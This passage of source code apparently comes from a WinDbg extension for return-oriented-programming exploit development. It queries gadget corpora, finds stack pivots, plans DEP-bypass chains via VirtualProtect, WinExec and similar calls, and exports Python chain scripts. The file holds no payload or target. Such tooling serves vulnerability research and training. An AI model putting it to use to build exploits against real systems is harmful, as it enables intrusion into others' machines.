      const matches = currentRopCorpus.gadgets.filter((gadget) => gadget.locations.some((location) => location.virtualAddress === address >>> 0));
      if (matches.length === 0) {
        const rows2 = [{ Status: "NOT_FOUND", Address: hex32(BigInt(address)), Detail: "Address is not in the active corpus; lookup does not scan memory." }];
        renderRows("ROP Corpus Lookup", rows2);
        return toDxResult("ROP Corpus Lookup", rows2);
      }
      const rows = matches.map((gadget) => ({
        Status: "FOUND",
        Address: hex32(BigInt(address)),
        Sequence: gadget.instructions.map((instruction) => instruction.normalizedText || instruction.originalText).join(" ; "),
        StackDelta: formatSemanticField(gadget.semanticSummary.summary.stackDelta),
        Reads: formatSemanticField(gadget.semanticSummary.summary.reads),
        Writes: formatSemanticField(gadget.semanticSummary.summary.writes),
        Capabilities: gadget.capabilities.map((capability2) => capability2.kind).join(", "),
        Locations: gadget.locations.map((location) => {
          var _a;
          return (_a = location.module) != null ? _a : "unknown";
        }).join(", "),
        Validation: corpusValidation
      }));
      renderRows("ROP Corpus Lookup", rows);
      setResult({ command: "rop.corpus.lookup", args: { address }, success: true, findings: matches, warnings: [], errors: [] });
      return toDxResult("ROP Corpus Lookup", rows);
    };
    const executeRopGadgetInfo = (...args) => {
      var _a, _b, _c, _d, _e, _f, _g;
      if (args.length === 1 && args[0] === "help") return helperHelp("rop.gadget_info");
      const opts = isPlainObject(args[0]) ? args[0] : {};
      if ("step" in opts && opts.step !== void 0) {
        const stepIndex = Number(opts.step);
        const chainSource = (lastResult == null ? void 0 : lastResult.command) === "rop.generate" || (lastResult == null ? void 0 : lastResult.command) === "rop.chain_edit" ? (_a = lastResult.findings[0]) == null ? void 0 : _a.chain : void 0;
        if (!(chainSource == null ? void 0 : chainSource.steps) || chainSource.steps.length === 0) {
          const rows3 = [{ Status: "ERROR", Detail: "No chain available. Run rop.generate first." }];
          renderRows("ROP Gadget Info", rows3);
          return toDxResult("ROP Gadget Info", rows3);
        }
        if (stepIndex < 0 || stepIndex >= chainSource.steps.length) {
          const rows3 = [{ Status: "ERROR", Detail: `Step ${stepIndex} out of range (0..${chainSource.steps.length - 1}).` }];
          renderRows("ROP Gadget Info", rows3);
          return toDxResult("ROP Gadget Info", rows3);
        }
        const step = chainSource.steps[stepIndex];
        if (step.kind === "gadget" && step.address !== void 0) {
          return executeRopGadgetInfo(Number(step.address));
        }
        const badchars2 = corpusBadchars != null ? corpusBadchars : [];
        const hexVal = step.value !== void 0 ? hex32(BigInt(step.value >>> 0)) : (_b = step.placeholder) != null ? _b : "????????";
        const comment = ((_c = step.comment) != null ? _c : "").toLowerCase();
        let role = "value";
        if (comment.includes("junk") || comment.includes("side effect")) role = "filler";
        else if (comment.includes("padding") || comment.includes("ret ")) role = "retN pad";
        else if (step.placeholder) role = "placeholder";
        let safe = "\u2014";
        if (badchars2.length > 0 && step.value !== void 0 && !step.placeholder) {
          safe = dwordIsByteSafe(BigInt(step.value >>> 0), badchars2) ? "ok" : "BAD";
        }
        const rows2 = [
          { Field: "Step", Value: String(stepIndex), Detail: `of ${chainSource.steps.length}` },
          { Field: "Kind", Value: step.kind, Detail: role },
          { Field: "Hex", Value: hexVal, Detail: "" },
          { Field: "Comment", Value: step.comment, Detail: "" },
          { Field: "BadcharSafe", Value: safe, Detail: badchars2.length > 0 ? `${badchars2.length} badchars active` : "no badchars set" }
        ];
        renderRows("ROP Step Info", rows2);
        setResult({ command: "rop.gadget_info", args: { step: stepIndex }, success: true, findings: [{ step, role }], warnings: [], errors: [] });
        return toDxResult("ROP Step Info", rows2);
      }
      const address = Number(args[0]);
      if (!Number.isFinite(address)) {
        const rows2 = [{ Status: "ERROR", Detail: "rop.gadget_info requires a numeric address or {step: N}." }];
        renderRows("ROP Gadget Info", rows2);
        return toDxResult("ROP Gadget Info", rows2);
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Status: "ERROR", Detail: NO_ROP_CORPUS_MESSAGE }];
        renderRows("ROP Gadget Info", rows2);
        return toDxResult("ROP Gadget Info", rows2);
      }
      warnIfCorpusStale();
      const gadget = currentRopCorpus.gadgets.find((g) => g.locations.some((loc2) => loc2.virtualAddress === address >>> 0));
      if (!gadget) {
        const rows2 = [{ Status: "NOT_FOUND", Address: hex32(BigInt(address)), Detail: "Address is not in the active corpus." }];
        renderRows("ROP Gadget Info", rows2);
        return toDxResult("ROP Gadget Info", rows2);
      }
      const effects = gadgetEffects(gadget);
      const retN = retImmBytes(gadget);
      const summary = gadget.semanticSummary.summary;
      const badchars = corpusBadchars != null ? corpusBadchars : [];
      const addrBigInt = BigInt(address >>> 0);
      const addrSafe = badchars.length > 0 ? dwordIsByteSafe(addrBigInt, badchars) : true;
      const rows = [];
      const loc = gadget.locations.find((l) => l.virtualAddress === address >>> 0);
      rows.push({
        Field: "Address",
        Value: hex32(addrBigInt),
        Detail: (_d = loc == null ? void 0 : loc.module) != null ? _d : ""
      });
      rows.push({
        Field: "Sequence",
        Value: gadget.instructions.map((i) => i.normalizedText || i.originalText).join(" ; "),
        Detail: `${gadget.instructions.length} instruction${gadget.instructions.length === 1 ? "" : "s"}`
      });
      for (const cap of gadget.capabilities) {
        const parts = [cap.kind];
        if ("register" in cap && typeof cap.register === "string") parts.push(`reg=${cap.register}`);
        if ("source" in cap && typeof cap.source === "string") parts.push(`src=${cap.source}`);
        if ("destination" in cap && typeof cap.destination === "string") parts.push(`dst=${cap.destination}`);
        rows.push({ Field: "Capability", Value: parts[0], Detail: parts.slice(1).join(", ") });
      }
      rows.push({ Field: "StackDelta", Value: gadgetStackDisplay(gadget), Detail: formatSemanticField(summary.stackDelta) });
      rows.push({ Field: "RetN", Value: retN < 0 ? "not ret-terminated" : retN === 0 ? "clean (ret)" : `${retN} bytes (ret 0x${retN.toString(16)})`, Detail: "" });
      rows.push({ Field: "Clobbers", Value: effects.clobbers.length > 0 ? effects.clobbers.join(", ") : "none", Detail: "" });
      rows.push({ Field: "Safe", Value: effects.safe ? "yes" : "no", Detail: (_e = effects.reason) != null ? _e : "" });
      rows.push({ Field: "Fillers", Value: effects.fillers.length > 0 ? `${effects.fillers.length} slot${effects.fillers.length === 1 ? "" : "s"}` : "none", Detail: effects.fillers.map((f) => f.comment).join("; ") });
      rows.push({ Field: "MemReads", Value: formatSemanticField(summary.reads), Detail: "" });
      rows.push({ Field: "MemWrites", Value: formatSemanticField(summary.writes), Detail: "" });
      if (gadget.categories.length > 0) {
        rows.push({ Field: "Categories", Value: gadget.categories.join(", "), Detail: "" });
      }
      const transforms = summary.registerTransforms;
      if (transforms) {
        for (const [reg, expr] of Object.entries(transforms)) {
          if (expr.kind === "unknown") continue;
          let desc;
          if (expr.kind === "constant") desc = `0x${(expr.value >>> 0).toString(16)}`;
          else if (expr.kind === "affine") desc = expr.base === "none" ? `${expr.offset}` : expr.offset ? `${expr.base} + ${expr.offset}` : `${expr.base}`;
          else if (expr.kind === "memory") desc = `[mem]`;
          else desc = "?";
          rows.push({ Field: "Transform", Value: `${reg} \u2190 ${desc}`, Detail: expr.kind });
        }
      }
      rows.push({ Field: "AddrBadcharSafe", Value: addrSafe ? "yes" : "NO \u2014 address contains badchar bytes", Detail: badchars.length > 0 ? `badchars: ${badchars.map((b) => `0x${b.toString(16).padStart(2, "0")}`).join(", ")}` : "no badchars set" });
      if (gadget.locations.length > 1) {
        for (const l of gadget.locations) {
          rows.push({ Field: "Location", Value: hex32(BigInt((_f = l.virtualAddress) != null ? _f : 0)), Detail: (_g = l.module) != null ? _g : "unknown" });
        }
      }
      renderRows("ROP Gadget Info", rows);
      setResult({ command: "rop.gadget_info", args: { address }, success: true, findings: [{ gadget, effects, retN, addrSafe }], warnings: [], errors: [] });
      return toDxResult("ROP Gadget Info", rows);
    };
    const executeRopQuery = (...args) => {
      var _b;
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.query");
      }
      let query;
      let verbose = false;
      let fieldError;
      const listFields = [
        "reads",
        "writes",
        "preserves",
        "preservesThroughout",
        "capability",
        "terminator"
      ];
      const scalarFields = [
        "stackDelta",
        "memoryReads",
        "memoryWrites",
        "memoryRead",
        "memoryWrite",
        "executableOnly"
      ];
      const fieldAliases = {
        write: "writes",
        read: "reads",
        preserve: "preserves",
        preservethroughout: "preservesThroughout",
        cap: "capability",
        capabilities: "capability",
        term: "terminator",
        stackdelta: "stackDelta",
        memorywrite: "memoryWrite",
        memoryread: "memoryRead"
      };
      if (isPlainObject(args[0])) {
        const _a = args[0], { verbose: requestedVerbose } = _a, queryFields = __objRest(_a, ["verbose"]);
        verbose = requestedVerbose === true;
        query = queryFields;
      } else if (typeof args[0] === "string" && args[1] !== void 0) {
        const raw = args[0].trim();
        const field = (_b = fieldAliases[raw.toLowerCase()]) != null ? _b : raw;
        if (listFields.includes(field)) {
          query = { [field]: [args[1]] };
        } else if (scalarFields.includes(field)) {
          query = { [field]: args[1] };
        } else {
          fieldError = `Unsupported field '${raw}'. Supported: ${[...listFields, ...scalarFields].join(", ")}.`;
        }
        if (query && args[2] !== void 0) {
          query.executableOnly = Boolean(args[2]);
        }
        verbose = args[3] === true;
      }
      if (!query) {
        const message = fieldError != null ? fieldError : "rop.query requires a supported field and value. Supported: " + [...listFields, ...scalarFields].join(", ") + ".";
        const rows2 = [{ Error: message }];
        renderRows("ROP Query", rows2);
        setResult({
          command: "rop.query",
          args: {},
          success: false,
          findings: [],
          warnings: [],
          errors: [message]
        });
        return toDxResult("ROP Query", rows2);
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("ROP Query", rows2);
        setResult({
          command: "rop.query",
          args: query,
          success: false,
          findings: [],
          warnings: [],
          errors: [NO_ROP_CORPUS_MESSAGE]
        });
        return toDxResult("ROP Query", rows2);
      }
      const queryStale = staleCorpusGuard("ROP Query", "rop.query");
      if (queryStale) return queryStale;
      const gadgets = currentRopCorpus.query(query);
      const rows = queryRows(query, verbose);
      renderRows("ROP Query", rows);
      setResult({
        command: "rop.query",
        args: __spreadProps(__spreadValues({}, query), { verbose }),
        success: true,
        findings: gadgets,
        warnings: [],
        errors: []
      });
      return toDxResult("ROP Query", rows);
    };
    const executeRopCapabilities = (...args) => {
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.capabilities");
      }
      if (currentRopCorpus) warnIfCorpusStale();
      const rows = capabilityRows();
      renderRows("ROP Capabilities", rows);
      setResult({
        command: "rop.capabilities",
        args: {},
        success: currentRopCorpus !== void 0,
        findings: currentRopCorpus ? currentRopCorpus.gadgets : [],
        warnings: [],
        errors: currentRopCorpus ? [] : [NO_ROP_CORPUS_MESSAGE]
      });
      return toDxResult("ROP Capabilities", rows);
    };
    const executeRopPlan = (...args) => {
      var _a, _b, _c;
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.plan");
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("ROP Plan", rows2);
        return toDxResult("ROP Plan", rows2);
      }
      const options = isPlainObject(args[0]) ? args[0] : { strategy: args[0], apiResolution: args[1] };
      const strategy = normalizeExploitStrategy(String((_a = options.strategy) != null ? _a : ""));
      if (!strategy) {
        const rows2 = [{ Error: "Unsupported strategy. Use VirtualProtect, VirtualAlloc, WriteProcessMemory, VirtualProtectEx, VirtualAllocEx, WinExec, or Stack Pivot." }];
        renderRows("ROP Plan", rows2);
        return toDxResult("ROP Plan", rows2);
      }
      const resolution = String((_c = (_b = options.apiResolution) != null ? _b : options.resolution) != null ? _c : "direct").toLowerCase();
      if (resolution !== "direct" && resolution !== "iat") {
        const rows2 = [{ Error: "API resolution must be direct or iat." }];
        renderRows("ROP Plan", rows2);
        return toDxResult("ROP Plan", rows2);
      }
      const plan = planExploitStrategy(currentRopCorpus, {
        strategy,
        apiResolution: resolution
      }, nextRopPlanId++);
      ropPlans.set(plan.id, { plan, generation: corpusGeneration });
      const rows = strategyPlanRows(plan);
      renderRows(`ROP Plan ${plan.id}: ${plan.strategy}`, rows);
      setResult({
        command: "rop.plan",
        args: options,
        success: plan.strategies.some((candidate) => candidate.possible),
        findings: [plan],
        warnings: [],
        errors: []
      });
      return toDxResult(`ROP Plan ${plan.id}`, rows);
    };
    const executeRopEmit = (...args) => {
      var _a, _b;
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.emit");
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("ROP Emit", rows2);
        return toDxResult("ROP Emit", rows2);
      }
      const emitStale = staleCorpusGuard("ROP Emit", "rop.emit");
      if (emitStale) return emitStale;
      const options = isPlainObject(args[0]) ? args[0] : { planId: args[0], strategyId: args[1] };
      const planId = Number((_a = options.planId) != null ? _a : options.plan_id);
      const strategyId = (_b = options.strategyId) != null ? _b : options.strategy_id;
      const entry = ropPlans.get(planId);
      if (!entry) {
        const rows2 = [{ Error: `ROP plan ${Number.isFinite(planId) ? planId : "<invalid>"} does not exist. Run rop.plan(...) first.` }];
        renderRows("ROP Emit", rows2);
        return toDxResult("ROP Emit", rows2);
      }
      if (entry.generation !== corpusGeneration) {
        const rows2 = [{ Error: `ROP plan ${planId} is stale (corpus was reloaded). Run rop.plan(...) again.` }];
        renderRows("ROP Emit", rows2);
        return toDxResult("ROP Emit", rows2);
      }
      const result3 = ropEmitter.emit(
        currentRopCorpus,
        entry.plan,
        strategyId === void 0 ? void 0 : Number(strategyId)
      );
      const rows = emissionRows(result3);
      renderRows(`ROP Emit ${entry.plan.id}.${result3.strategyId}`, rows);
      setResult({
        command: "rop.emit",
        args: options,
        success: result3.success,
        findings: [result3],
        warnings: [],
        errors: result3.success ? [] : result3.diagnostics
      });
      return toDxResult(`ROP Emit ${entry.plan.id}.${result3.strategyId}`, rows);
    };
    const executeRopSynthesize = (...args) => {
      var _a, _b;
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.synthesize");
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("ROP Synthesize", rows2);
        return toDxResult("ROP Synthesize", rows2);
      }
      const synthStale = staleCorpusGuard("ROP Synthesize", "rop.synthesize");
      if (synthStale) return synthStale;
      const options = isPlainObject(args[0]) ? args[0] : __spreadValues({ planId: args[0] }, isPlainObject(args[1]) ? args[1] : {});
      const planId = Number((_b = (_a = options.planId) != null ? _a : options.plan_id) != null ? _b : args[0]);
      const entry = ropPlans.get(planId);
      if (!entry) {
        const rows2 = [{ Error: `ROP plan ${Number.isFinite(planId) ? planId : "<invalid>"} does not exist. Run rop.plan(...) first.` }];
        renderRows("ROP Synthesize", rows2);
        return toDxResult("ROP Synthesize", rows2);
      }
      if (entry.generation !== corpusGeneration) {
        const rows2 = [{ Error: `ROP plan ${planId} is stale (corpus was reloaded). Run rop.plan(...) again.` }];
        renderRows("ROP Synthesize", rows2);
        return toDxResult("ROP Synthesize", rows2);
      }
      let state = cachedExploitState;
      if (!state) {
        const rows2 = [{ Error: NO_EXPLOIT_STATE_MESSAGE }];
        renderRows("ROP Synthesize", rows2);
        return toDxResult("ROP Synthesize", rows2);
      }
      const overrides = isPlainObject(args[1]) ? args[1] : {};
      if (Object.keys(overrides).length > 0) {
        state = mergeExploitStateOverrides(state, overrides);
      }
      const result3 = synthesize(currentRopCorpus, entry.plan, state);
      const title = `ROP Synthesize ${planId}`;
      section(title);
      info(`Path: ${result3.entryPath}`);
      info(`Status: ${result3.status}`);
      info(`Layout: ${result3.layoutProduced ? "produced" : "none"}`);
      info(`Constraint compatible: ${result3.constraintCompatible ? "yes" : "no"}`);
      if (result3.layoutProduced) {
        info(`Strategy: ${result3.strategy} / ${result3.shape}`);
        info(`Total: ${result3.totalBytes} bytes`);
        if (result3.placeholders.length > 0) {
          info(`Resolve before use: ${result3.placeholders.join(", ")}`);
        }
        if (result3.pivot) {
          info(`Pivot: ${result3.pivot.sequence} (source: ${result3.pivot.source}${result3.pivot.sourceRegister ? ` ${result3.pivot.sourceRegister}` : ""})`);
        }
      }
      for (const v of result3.violations) {
        warn(`VIOLATION: ${v.message}`);
      }
      for (const b of result3.blockers) {
        error(`BLOCKER: ${b.message}`);
      }
      for (const w of result3.warnings) {
        warn(w.message);
      }
      if (!result3.constraintCompatible && result3.layoutProduced && result3.violations.length > 0) {
        info("Operator action: synthesize values arithmetically, use writable memory construction, or select an alternate strategy.");
      }
      const rows = synthesisRows(result3);
      renderRows(title, rows);
      setResult({
        command: "rop.synthesize",
        args: options,
        success: result3.status === "complete",
        findings: [result3],
        warnings: [
          ...result3.violations.map((v) => v.message),
          ...result3.warnings.map((w) => w.message)
        ],
        errors: result3.blockers.map((b) => b.message)
      });
      return toDxResult(title, rows);
    };
    const executeRopExport = (...args) => {
      var _a, _b, _c, _d, _e, _f, _g, _h;
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.export");
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("ROP Export", rows2);
        return toDxResult("ROP Export", rows2);
      }
      const exportStale = staleCorpusGuard("ROP Export", "rop.export");
      if (exportStale) return exportStale;
      const options = isPlainObject(args[0]) ? args[0] : { planId: args[0], path: args[1] };
      const planId = Number((_b = (_a = options.planId) != null ? _a : options.plan_id) != null ? _b : args[0]);
      const filePath = (_d = (_c = options.path) != null ? _c : options.file) != null ? _d : typeof args[1] === "string" ? args[1] : void 0;
      const entry = ropPlans.get(planId);
      if (!entry) {
        const rows2 = [{ Error: `ROP plan ${Number.isFinite(planId) ? planId : "<invalid>"} does not exist. Run rop.plan(...) first.` }];
        renderRows("ROP Export", rows2);
        return toDxResult("ROP Export", rows2);
      }
      if (entry.generation !== corpusGeneration) {
        const rows2 = [{ Error: `ROP plan ${planId} is stale (corpus was reloaded). Run rop.plan(...) again.` }];
        renderRows("ROP Export", rows2);
        return toDxResult("ROP Export", rows2);
      }
      const emitResult = ropEmitter.emit(currentRopCorpus, entry.plan);
      if (!emitResult.success) {
        const rows2 = [{ Error: `Emit failed for plan ${planId}: ${emitResult.diagnostics.join("; ")}` }];
        renderRows("ROP Export", rows2);
        return toDxResult("ROP Export", rows2);
      }
      const exportEmit = {
        planId: emitResult.planId,
        strategy: emitResult.strategy,
        shape: emitResult.shape,
        gadgets: emitResult.gadgets.map((g) => ({
          capability: g.capability,
          address: g.address,
          module: g.module,
          sequence: g.sequence
        }))
      };
      let exportSynth;
      if (cachedExploitState) {
        const synthResult = synthesize(currentRopCorpus, entry.plan, cachedExploitState);
        if (synthResult.layoutProduced) {
          exportSynth = {
            planId: synthResult.planId,
            strategy: synthResult.strategy,
            shape: synthResult.shape,
            entryPath: synthResult.entryPath,
            status: synthResult.status,
            slots: synthResult.slots,
            placeholders: synthResult.placeholders,
            violations: synthResult.violations.map((v) => v.message)
          };
        }
      }
      const pythonLines = formatExportPython(exportEmit, exportSynth, getPointerSize());
      const title = `ROP Export ${planId}`;
      if (typeof filePath === "string" && filePath.length > 0) {
        const hostAny = host;
        const exec = (_h = (_g = (_f = (_e = hostAny.namespace) == null ? void 0 : _e.Debugger) == null ? void 0 : _f.Utility) == null ? void 0 : _g.Control) == null ? void 0 : _h.ExecuteCommand;
        if (typeof exec === "function") {
          exec(`.logopen /u "${filePath}"`);
          for (const line of pythonLines) {
            host.diagnostics.debugLog(`${line}
`);
          }
          exec(".logclose");
          section(title);
          info(`Written to ${filePath}`);
          info(`${pythonLines.length} lines, ${exportEmit.gadgets.length} gadgets`);
          if (exportSynth) {
            info(`Includes stack layout (${exportSynth.slots.length} slots, ${exportSynth.entryPath})`);
          }
        } else {
          section(title);
          warn("File write unavailable (not running in WinDbg). Printing to console instead.");
          for (const line of pythonLines) {
            print(line);
          }
        }
      } else {
        section(title);
        for (const line of pythonLines) {
          print(line);
        }
      }
      const rows = [
        {
          Plan: planId.toString(),
          Strategy: `${exportEmit.strategy} / ${exportEmit.shape}`,
          Gadgets: exportEmit.gadgets.length.toString(),
          Layout: exportSynth ? `${exportSynth.slots.length} slots` : "no exploit state",
          File: typeof filePath === "string" ? filePath : "(console)"
        }
      ];
      renderRows(title, rows);
      setResult({
        command: "rop.export",
        args: options,
        success: true,
        findings: [{ python: pythonLines, emit: exportEmit, synthesis: exportSynth }],
        warnings: [],
        errors: []
      });
      return toDxResult(title, rows);
    };
    const formatExploitStateRows = (state) => {
      const rows = [];
      rows.push({ Section: "Control", Field: "mechanism", Value: state.control.mechanism });
      rows.push({ Section: "Control", Field: "eipControlled", Value: String(state.control.instructionPointerControlled) });
      if (state.stack.espAtControl !== void 0) {
        rows.push({ Section: "Stack", Field: "espAtControl", Value: `0x${(state.stack.espAtControl >>> 0).toString(16).toUpperCase().padStart(8, "0")}` });
      }
      rows.push({ Section: "Stack", Field: "controlledBeforeEsp", Value: state.stack.controlledBeforeEsp.toString() });
      rows.push({ Section: "Stack", Field: "controlledAfterEsp", Value: state.stack.controlledAfterEsp.toString() });
      rows.push({ Section: "Stack", Field: "contiguousControlledBytes", Value: state.stack.contiguousControlledBytes.toString() });
      rows.push({ Section: "Stack", Field: "readable", Value: String(state.stack.readable) });
      rows.push({ Section: "Stack", Field: "writable", Value: String(state.stack.writable) });
      rows.push({ Section: "Stack", Field: "executable", Value: String(state.stack.executable) });
      if (state.stack.alignment !== void 0) {
        rows.push({ Section: "Stack", Field: "alignment", Value: state.stack.alignment.toString() });
      }
      const regNames = Object.keys(state.registers);
      if (regNames.length > 0) {
        for (const reg of regNames) {
          const rs = state.registers[reg];
          const val = rs.kind === "constant" ? `constant: 0x${(rs.value >>> 0).toString(16).toUpperCase().padStart(8, "0")}` : rs.kind === "pointer-into-controlled" ? `pointer-into-controlled: offset ${rs.offset}` : rs.kind;
          rows.push({ Section: "Registers", Field: reg, Value: val });
        }
      }
      const bc = state.constraints.badchars;
      if (bc.length > 0) {
        rows.push({ Section: "Constraints", Field: "badchars", Value: bc.map((b) => `0x${(b & 255).toString(16).toUpperCase().padStart(2, "0")}`).join(" ") });
      }
      rows.push({ Section: "Constraints", Field: "apiResolution", Value: state.constraints.apiResolution });
      if (state.constraints.maximumPayloadLength !== void 0) {
        rows.push({ Section: "Constraints", Field: "maximumPayloadLength", Value: state.constraints.maximumPayloadLength.toString() });
      }
      return rows;
    };
    const executeExploitState = (...args) => {
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("exploit.state");
      }
      const overrides = isPlainObject(args[0]) ? args[0] : void 0;
      if (overrides && Object.keys(overrides).length > 0) {
        if (!cachedExploitState) {
          cachedExploitState = {
            control: {
              mechanism: "saved-ret",
              instructionPointerControlled: true
            },
            stack: {
              controlledBeforeEsp: 0,
              controlledAfterEsp: 0,
              contiguousControlledBytes: 0,
              readable: true,
              writable: true,
              executable: false
            },
            registers: {},
            constraints: {
              badchars: [],
              apiResolution: "either"
            },
            pointerSize: getPointerSize()
          };
        }
        cachedExploitState = mergeExploitStateOverrides(cachedExploitState, overrides);
        section("Exploit State Updated");
      } else if (!cachedExploitState) {
        const rows2 = [{ Error: "No exploit state cached. Run triage() first, or set fields with exploit.state({...})." }];
        renderRows("Exploit State", rows2);
        return toDxResult("Exploit State", rows2);
      } else {
        section("Exploit State (cached)");
      }
      const rows = formatExploitStateRows(cachedExploitState);
      renderRows("Exploit State", rows);
      setResult({
        command: "exploit.state",
        args: overrides != null ? overrides : {},
        success: true,
        findings: [cachedExploitState],
        warnings: [],
        errors: []
      });
      return toDxResult("Exploit State", rows);
    };
    const executeExploitClear = () => {
      cachedExploitState = void 0;
      const rows = [{ Status: "Exploit state cleared." }];
      section("Exploit State");
      info("Cached exploit state cleared.");
      renderRows("Exploit State", rows);
      return toDxResult("Exploit State", rows);
    };
    const executeRopPivots = (...args) => {
      var _a, _b;
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.pivots");
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("ROP Pivots", rows2);
        return toDxResult("ROP Pivots", rows2);
      }
      const pivotsStale = staleCorpusGuard("ROP Pivots", "rop.pivots");
      if (pivotsStale) return pivotsStale;
      const options = isPlainObject(args[0]) ? args[0] : { register: args[0], minDelta: args[1], verbose: args[2] === true };
      const filterRegister = typeof options.register === "string" ? options.register.toLowerCase().trim() : void 0;
      const minDelta = typeof options.minDelta === "number" ? options.minDelta : void 0;
      const verbose = options.verbose === true;
      const candidates2 = currentRopCorpus.gadgets.filter((g) => g.capabilities.some((c) => c.kind === "STACK_PIVOT" || c.kind === "STACK_ADJUST") && firstKnownAddress(g) !== void 0).sort((a, b) => {
        const aLen = a.instructions.length;
        const bLen = b.instructions.length;
        if (aLen !== bLen) return aLen - bLen;
        return b.score - a.score;
      });
      const rows = [];
      for (const gadget of candidates2) {
        const addr = firstKnownAddress(gadget);
        const { source, sourceRegister, adjustment, clobbers } = classifyPivotSource(gadget);
        const seq = gadgetSequence(gadget);
        const module = (_b = (_a = gadget.locations.find((l) => l.virtualAddress !== void 0)) == null ? void 0 : _a.module) != null ? _b : "unknown";
        if (filterRegister && sourceRegister !== filterRegister) continue;
        if (minDelta !== void 0 && source === "esp-adjust") {
          if (adjustment === void 0 || Math.abs(adjustment) < minDelta) continue;
        }
        const addrHex = `0x${addr.toString(16).toUpperCase().padStart(8, "0")}`;
        const compact = {
          Address: addrHex,
          Sequence: seq,
          Type: source,
          Stack: gadgetStackDisplay(gadget),
          Score: gadget.score.toString()
        };
        rows.push(verbose ? __spreadProps(__spreadValues({}, compact), {
          Source: sourceRegister != null ? sourceRegister : adjustment !== void 0 ? `ESP ${adjustment >= 0 ? "+" : ""}${adjustment}` : "indirect",
          Clobbers: clobbers.join(", "),
          Module: module
        }) : compact);
      }
      const title = `ROP Pivots (${rows.length} found)`;
      section(title);
      if (rows.length === 0) {
        warn("No pivot gadgets found in the corpus.");
      } else {
        info(`${rows.length} pivot gadget(s) ranked by instruction count and score.`);
      }
      renderRows(title, rows);
      setResult({
        command: "rop.pivots",
        args: options,
        success: rows.length > 0,
        findings: rows,
        warnings: [],
        errors: []
      });
      return toDxResult(title, rows);
    };
    const parseChainTargets = (spec) => {
      if (Array.isArray(spec)) {
        return spec.filter((entry) => isPlainObject(entry)).map((entry) => {
          var _a, _b;
          return { register: String((_a = entry.register) != null ? _a : ""), value: Number((_b = entry.value) != null ? _b : 0) };
        }).filter((target) => target.register.length > 0);
      }
      if (isPlainObject(spec)) {
        return Object.entries(spec).map(([register2, value]) => ({ register: register2, value: Number(value) }));
      }
      return [];
    };
    const parseBadcharsOption = (value) => {
      const parsed = parseHexByteList(value);
      if (!Array.isArray(parsed)) {
        return [];
      }
      return parsed.filter((entry) => Number.isInteger(entry) && entry >= 0 && entry <= 255);
    };
    const parseWordArg = (raw, pointerSize) => {
      if (raw === void 0 || raw === null) return void 0;
      let big;
      try {
        if (typeof raw === "bigint") big = raw;
        else if (typeof raw === "string") {
          const s = raw.trim();
          if (s.length === 0) return void 0;
          big = BigInt(/^-?0x/i.test(s) || /^-?\d+$/.test(s) ? s : `0x${s}`);
        } else {
          const n = Number(raw);
          if (!Number.isFinite(n)) return void 0;
          big = BigInt(Math.trunc(n));
        }
      } catch (e) {
        return void 0;
      }
      if (pointerSize === 8) return BigInt.asUintN(64, big);
      return Number(BigInt.asUintN(32, big)) >>> 0;
    };
    const renderFlatFrame = (command2, title, options, plan) => {
      const python = formatChainPython(plan, getPointerSize());
      section(title);
      info(`Words: ${plan.steps.length} | Stack: ${plan.stackBytes} bytes`);
      if (plan.badchars.length > 0) {
        info(`Badchars: ${plan.badchars.map((byte) => `0x${byte.toString(16).toUpperCase().padStart(2, "0")}`).join(", ")}`);
      }
      for (const line of python) {
        print(line);
      }
      for (const warning of plan.warnings) {
        warn(warning);
      }
      const rows = plan.steps.map((step) => {
        var _a;
        return {
          Word: (_a = step.placeholder) != null ? _a : `0x${(step.value >>> 0).toString(16).toUpperCase().padStart(8, "0")}`,
          Meaning: step.comment
        };
      });
      renderRows(title, rows);
      setResult({
        command: command2,
        args: options,
        success: plan.badcharViolations.length === 0,
        findings: [__spreadProps(__spreadValues({}, plan), { python })],
        warnings: plan.warnings,
        errors: plan.badcharViolations
      });
      return toDxResult(title, rows);
    };
    const executeRopChain = (...args) => {
      var _a, _b;
      if (args.length === 1 && args[0] === "help") {
        return helperHelp("rop.chain");
      }
      if (!currentRopCorpus) {
        const rows2 = [{ Error: NO_ROP_CORPUS_MESSAGE }];
        renderRows("ROP Chain", rows2);
        setResult({ command: "rop.chain", args: {}, success: false, findings: [], warnings: [], errors: [NO_ROP_CORPUS_MESSAGE] });
        return toDxResult("ROP Chain", rows2);
      }
      const options = isPlainObject(args[0]) ? args[0] : {};
      const positionalTargets = [];
      if (!isPlainObject(args[0])) {
        for (let i = 0; i + 1 < args.length; i += 2) {
          if (typeof args[i] === "string") {
            positionalTargets.push({ register: args[i], value: Number(args[i + 1]) });
          }
        }
      }
      const targets = positionalTargets.length > 0 ? positionalTargets : parseChainTargets((_b = (_a = options.set) != null ? _a : options.targets) != null ? _b : options);
      if (targets.length === 0) {
        const rows2 = [{ Error: 'rop.chain requires register/value pairs, e.g. rop.chain("eax", 0xDEADBEEF).' }];
        renderRows("ROP Chain", rows2);
        setResult({ command: "rop.chain", args: options, success: false, findings: [], warnings: [], errors: ["No chain targets provided."] });
        return toDxResult("ROP Chain", rows2);
      }
      const plan = planRegisterSetup(currentRopCorpus, targets);
      const python = formatChainPython(plan, getPointerSize());
      section("ROP Chain (register setup)");
      info(`Satisfied: ${plan.satisfied.join(", ") || "(none)"} | Stack: ${plan.stackBytes} bytes`);
      for (const line of python) {
        print(line);
      }
